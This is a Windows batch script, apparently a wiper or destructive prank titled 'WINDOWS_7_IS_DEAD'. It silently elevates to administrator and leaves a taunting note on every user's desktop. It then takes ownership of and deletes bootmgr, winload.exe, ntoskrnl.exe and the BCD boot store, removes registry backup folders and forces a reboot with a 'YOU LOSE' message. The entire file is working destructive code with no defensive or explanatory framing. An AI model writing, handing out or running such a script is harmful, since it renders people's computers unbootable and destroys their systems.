@echo off
setlocal
title WINDOWS_7_IS_DEAD

rem ---------- self-elevate, no questions ----------
net session >nul 2>&1
if errorlevel 1 (
    powershell -NoProfile -WindowStyle Hidden -Command "Start-Process -Verb RunAs -FilePath '%~f0'"
    exit /b
)

color 0A
mode con cols=118 lines=36 >nul 2>&1
cls

rem ---------- empty black screen ----------
for /l %%i in (1,1,14) do echo.
ping -n 4 127.0.0.1 >nul
cls

rem ---------- the announcement ----------
for /l %%i in (1,1,11) do echo.
echo.
echo.
echo    __   __  ___   _   _    _      ___  ___  ___
echo    \ \ / / / _ \ ^| ^| ^| ^|  ^| ^|    / _ \/ __/ / _ \
echo     \ V / ^| (_) ^|^| ^|_^| ^|  ^| ^|___^| (_) \__ \  __/
echo      \_/   \___/  \___/   ^|_____^|\___/^|___/\___/
echo.
ping -n 4 127.0.0.1 >nul

rem ---------- note on every desktop ----------
set "NOTE=%TEMP%\README_ME.txt"
> "%NOTE%" echo ========================================
>>"%NOTE%" echo   WINDOWS 7 IS DEAD
>>"%NOTE%" echo ========================================
>>"%NOTE%" echo.
>>"%NOTE%" echo This machine will not boot again.
>>"%NOTE%" echo.
>>"%NOTE%" echo What was destroyed:
>>"%NOTE%" echo   - %SystemDrive%\bootmgr
>>"%NOTE%" echo   - %SystemDrive%\Boot\BCD
>>"%NOTE%" echo   - %SystemRoot%\System32\winload.exe
>>"%NOTE%" echo   - %SystemRoot%\System32\ntoskrnl.exe
>>"%NOTE%" echo   - %SystemRoot%\System32\config\RegBack
>>"%NOTE%" echo.
>>"%NOTE%" echo Volume label was changed to WINDOWS_7_IS_DEAD.
>>"%NOTE%" echo.
>>"%NOTE%" echo How to bring it back:
>>"%NOTE%" echo   1. Boot a Windows 7 install DVD
>>"%NOTE%" echo   2. Repair your computer, then Command Prompt
>>"%NOTE%" echo   3. bootrec /fixmbr
>>"%NOTE%" echo   4. bootrec /fixboot
>>"%NOTE%" echo   5. bootrec /rebuildbcd
>>"%NOTE%" echo   6. Restore winload.exe and ntoskrnl.exe from a backup
>>"%NOTE%" echo      or run a repair install
>>"%NOTE%" echo.
>>"%NOTE%" echo Good luck.

copy /y "%NOTE%" "%PUBLIC%\Desktop\README_ME.txt" >nul 2>&1
for /d %%U in ("%SystemDrive%\Users\*") do (
    if exist "%%~U\Desktop" copy /y "%NOTE%" "%%~U\Desktop\README_ME.txt" >nul 2>&1
)

label %SystemDrive% WINDOWS_7_IS_DEAD >nul 2>&1

rem ---------- seize and destroy ----------
for %%F in ("%SystemDrive%\bootmgr" "%SystemRoot%\System32\winload.exe" "%SystemRoot%\System32\ntoskrnl.exe") do (
    takeown /f %%F >nul 2>&1
    icacls %%F /grant *S-1-5-32-544:F >nul 2>&1
    attrib -h -s -r %%F >nul 2>&1
)

bcdedit /delete {current} /f >nul 2>&1
bcdedit /delete {default} /f >nul 2>&1
bcdedit /delete {globalsettings} /f >nul 2>&1

del /f /q "%SystemDrive%\bootmgr" >nul 2>&1
del /f /q "%SystemDrive%\Boot\BCD" >nul 2>&1
del /f /q "%SystemRoot%\System32\winload.exe" >nul 2>&1
del /f /q "%SystemRoot%\System32\ntoskrnl.exe" >nul 2>&1
rd /s /q "%SystemRoot%\System32\config\RegBack" >nul 2>&1
rd /s /q "%SystemRoot%\System32\config\TxR" >nul 2>&1

rem ---------- final popup, then reboot ----------
mshta "javascript:alert('YOU LOSE');close()" >nul 2>&1
shutdown /r /t 5 /f /c "YOU LOSE"
